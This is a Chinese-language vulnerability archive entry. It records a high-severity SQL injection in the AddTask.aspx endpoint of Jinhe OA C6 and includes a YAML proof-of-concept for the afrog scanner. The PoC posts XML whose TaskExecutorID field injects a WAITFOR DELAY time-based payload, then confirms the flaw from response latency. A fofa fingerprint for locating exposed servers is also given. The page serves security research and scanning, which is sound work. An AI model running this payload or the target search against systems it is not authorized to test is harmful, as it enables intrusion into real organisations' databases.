---
title: 'jinhe-oa-addtask-sqli: 金和OA-AddTask.aspx存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: 金和OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-addtask-sqli.yaml
biupoc_url: https://poc.biu.life/ti/8ejAYwAJtS3E15Vel6SJ3yYJofyY_ZWkagmaXqV5M62RnhF8makx-BFWaOv2E2IHR2keUHYKT0CIU8RjQziajgodxbaiMy_5QTIRKQYs2jHQFwAFo_MoYUey
references:
- https://mrxn.net/jswz/jhsoft-AddTask-sqli-xxe.html
- https://zone.ci/e/tags/?tagname=sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://mrxn.net/jswz/page/16
---

# jinhe-oa-addtask-sqli: 金和OA-AddTask.aspx存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8ejAYwAJtS3E15Vel6SJ3yYJofyY_ZWkagmaXqV5M62RnhF8makx-BFWaOv2E2IHR2keUHYKT0CIU8RjQziajgodxbaiMy_5QTIRKQYs2jHQFwAFo_MoYUey) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金和OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金和OA C6 AddTask.aspx 接口处存在SQL注入漏洞fofa: icon_hash="1259797304"

## PoC

```yaml
id: jinhe-oa-addtask-sqli

info:
  name: 金和OA-AddTask.aspx存在SQL注入漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |-
    金和OA C6 AddTask.aspx 接口处存在SQL注入漏洞
    fofa: icon_hash="1259797304"
  reference:
    - https://mrxn.net/jswz/jhsoft-AddTask-sqli-xxe.html
  tags: jinhe,oa,sqli
  created: 2025/08/19

set:
  hostname: request.url.host

rules:
  r0:
    request:
      method: POST
      path: /c6/Jhsoft.Web.dailytaskmanage/AddTask.aspx/
      headers:
        Content-Type: application/xml
      body: |
        <root>
          <Page>
            <PageName>TaskDetect</PageName>
          </Page>
          <StartTime>2025-01-01 00:00:00</StartTime>
          <EndTime>2025-01-01 00:00:00</EndTime>
          <TaskExecutorID>3');WAITFOR DELAY'0:0:5'-- </TaskExecutorID>
        </root>
    expression: response.status == 200 && response.latency <= 7000 &&  response.latency >= 5000
  r1:
    request:
      method: POST
      path: /c6/Jhsoft.Web.dailytaskmanage/AddTask.aspx/
      headers:
        Content-Type: application/xml
      body: |
        <root>
          <Page>
            <PageName>TaskDetect</PageName>
          </Page>
          <StartTime>2025-01-01 00:00:00</StartTime>
          <EndTime>2025-01-01 00:00:00</EndTime>
          <TaskExecutorID>3');WAITFOR DELAY'0:0:10'-- </TaskExecutorID>
        </root>
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_jinhe-oa-addtask-sqli-金和oa-addtask-aspx存在sql注入漏洞.yaml`](../../pocs/2025/2025_jinhe-oa-addtask-sqli-金和oa-addtask-aspx存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-addtask-sqli.yaml
- https://mrxn.net/jswz/jhsoft-AddTask-sqli-xxe.html
- https://zone.ci/e/tags/?tagname=sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://mrxn.net/jswz/page/16
